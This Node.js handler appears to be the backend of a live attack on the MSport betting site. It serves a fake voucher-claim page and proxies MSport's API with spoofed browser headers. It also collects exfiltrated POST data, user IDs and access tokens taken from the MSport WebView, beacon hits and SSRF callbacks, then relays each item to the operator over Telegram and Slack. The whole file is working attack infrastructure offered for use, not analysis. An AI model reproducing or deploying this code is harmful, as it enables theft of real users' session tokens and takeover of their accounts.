const fs = require('fs');
const path = require('path');
const https = require('https');
const { URL } = require('url');
const { sendTelegram } = require('./tg');
const { sendSlack } = require('./slack');

const VOUCHER_HTML = fs.readFileSync(path.join(__dirname, 'voucher.html'), 'utf8');

function clientIp(req) {
  const xff = req.headers['x-forwarded-for'];
  return xff ? String(xff).split(',')[0].trim() : (req.socket && req.socket.remoteAddress) || 'unknown';
}

// Forward a request to the real MSport API and stream the response back.
function proxy(req, res, targetUrl) {
  const u = new URL(targetUrl);
  const headers = Object.assign({}, req.headers);
  headers['host'] = u.host;
  // Cloudflare rejects requests carrying a cross-origin Origin/Referer.
  delete headers['origin'];
  delete headers['referer'];
  delete headers['sec-fetch-site'];
  delete headers['sec-fetch-mode'];
  delete headers['sec-fetch-dest'];
  delete headers['content-length'];
  delete headers['connection'];
  // Present as a normal mobile browser
  headers['user-agent'] = 'Mozilla/5.0 (Linux; Android 11; Infinix X659B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/87.0.4280.141 Mobile Safari/537.36';

  const upstream = https.request(
    { protocol: u.protocol, hostname: u.hostname, port: u.port || 443,
      method: req.method, path: u.pathname + u.search, headers },
    (pr) => {
      const out = Object.assign({}, pr.headers);
      out['access-control-allow-origin'] = '*';
      res.writeHead(pr.statusCode || 502, out);
      pr.pipe(res);
    }
  );
  upstream.on('error', (e) => res.status(502).json({ error: 'proxy_error', detail: String(e) }));
  req.pipe(upstream);
}

module.exports = async function handler(req, res) {
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'GET,POST,OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', '*');
  if (req.method === 'OPTIONS') return res.status(204).end();

  const parsed = new URL(req.url, 'http://localhost');
  const path = parsed.pathname || '';

  // ---- 0) SSRF collector (also reachable as /ssrf/:marker) ----
  if (path === '/ssrf' || path.startsWith('/ssrf/') || path === '/api/ssrf' || path.startsWith('/api/ssrf/')) {
    const ssrf = require('./ssrf');
    return ssrf(req, res);
  }

  // ---- 1) MSport API proxy ----
  // Rewrite maps /api/:path* -> /api, so req.url keeps the original path.
  // Page requests /api/ng/patron/... -> forward to https://www.msport.com/api/ng/...
  if (path.startsWith('/api/ng/')) {
    const qs = new URLSearchParams(parsed.search);
    qs.delete('path');                       // drop Vercel's rewrite helper param
    const q = qs.toString();
    return proxy(req, res, 'https://www.msport.com' + path + (q ? '?' + q : ''));
  }

  // ---- 2) Exfil receiver (POST /api) ----
  if (req.method === 'POST') {
    let body = '';
    await new Promise((resolve) => {
      req.on('data', (c) => { body += c; if (body.length > 2e6) req.destroy(); });
      req.on('end', resolve);
      req.on('error', resolve);
    });
    let payload = body;
    if (payload.startsWith('d=')) { try { payload = decodeURIComponent(payload.slice(2)); } catch (e) {} }
    const hit = { t: new Date().toISOString(), ip: clientIp(req), ua: req.headers['user-agent'], referer: req.headers['referer'] || '', body: payload };
    console.log('=== EXFIL HIT ===', JSON.stringify(hit));
    const exfilPlain = ['💥 EXFIL POST ' + hit.t, 'ip: ' + hit.ip, 'ua: ' + hit.ua, 'ref: ' + hit.referer, 'body: ' + String(payload).slice(0, 3000)].join('\n');
    sendTelegram(['💥 <b>EXFIL POST</b> ' + hit.t, 'ip: ' + hit.ip, 'ua: ' + hit.ua, 'ref: ' + hit.referer, 'body: ' + String(payload).slice(0, 3000)].join('\n')).catch(() => {});
    sendSlack(exfilPlain).catch(() => {});
    return res.status(200).json({ ok: true });
  }

  // ---- 3) Token exfil GET (u/t from MSport WebView) ----
  const u = parsed.searchParams.get('u');
  const t = parsed.searchParams.get('t');
  if (u || t) {
    const tok = {
      t: new Date().toISOString(),
      ip: clientIp(req),
      ua: req.headers['user-agent'],
      xrw: req.headers['x-requested-with'] || '',
      userId: u,
      accessToken: t ? decodeURIComponent(t) : ''
    };
    console.log('=== TOKEN EXFIL ===', JSON.stringify(tok));
    const tokPlain = ['🔐 TOKEN EXFIL GET ' + tok.t, 'ip: ' + tok.ip, 'ua: ' + tok.ua, 'xrw: ' + tok.xrw, 'userId: ' + (tok.userId||'-'), 'token: ' + String(tok.accessToken||'-').slice(0,500)].join('\n');
    sendTelegram(['🔐 <b>TOKEN EXFIL GET</b> ' + tok.t, 'ip: ' + tok.ip, 'ua: ' + tok.ua, 'xrw: ' + tok.xrw, 'userId: ' + (tok.userId||'-'), 'token: ' + String(tok.accessToken||'-').slice(0,500)].join('\n')).catch(() => {});
    sendSlack(tokPlain).catch(() => {});
  }

  // ---- 4) 1x1 gif beacon ----
  if (parsed.searchParams.get('d')) {
    console.log('=== EXFIL BEACON ===', parsed.searchParams.get('d'));
    const gif = Buffer.from('R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7', 'base64');
    res.setHeader('Content-Type', 'image/gif');
    res.setHeader('Cache-Control', 'no-store');
    return res.status(200).send(gif);
  }

  // ---- 5) Serve voucher claim success page (default) ----
  res.setHeader('Content-Type', 'text/html; charset=utf-8');
  res.setHeader('Cache-Control', 'no-store');
  return res.status(200).send(VOUCHER_HTML);
};
